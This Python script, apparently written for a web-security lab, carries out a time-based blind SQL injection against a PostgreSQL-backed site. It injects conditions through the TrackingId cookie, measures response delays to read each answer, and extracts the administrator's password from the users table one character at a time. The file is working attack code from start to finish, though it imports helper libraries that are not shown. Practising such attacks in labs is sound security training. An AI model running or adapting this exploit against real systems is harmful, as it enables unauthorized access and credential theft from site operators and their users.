#!/usr/bin/env python3
import argparse
import sys
from time import perf_counter

from lib import blind
from lib.client import Target
from lib.dialects import POSTGRES

DIALECT = POSTGRES
EXPR = "SELECT password FROM users WHERE username='administrator'"
DELAY = 5
THRESHOLD = 2.5


def build_ask(target: Target, tracking_id: str) -> blind.Ask:
    def ask(condition: str) -> bool:
        payload = blind.time_payload(tracking_id, condition, DIALECT, DELAY)
        start = perf_counter()
        target.get("/", inject={"TrackingId": payload})
        return perf_counter() - start >= THRESHOLD
    return ask


def main() -> None:
    ap = argparse.ArgumentParser()
    ap.add_argument("url")
    ap.add_argument("--tracking-id")
    ap.add_argument("--session")
    args = ap.parse_args()

    with Target.from_url(args.url, session=args.session, timeout=DELAY + 10) as target:
        tracking_id = args.tracking_id or target.grab_cookie("TrackingId")
        if not tracking_id:
            sys.exit("no TrackingId from server; pass --tracking-id")
        ask = build_ask(target, tracking_id)
        assert ask("1=1") and not ask("1=2"), "database not wired correctly"
        value = blind.extract_string(
            ask, EXPR, DIALECT, on_char=lambda i, c: print(f"[{i:2}] {c!r}")
        )
        print("\nrecovered:", value)


if __name__ == "__main__":
    main()
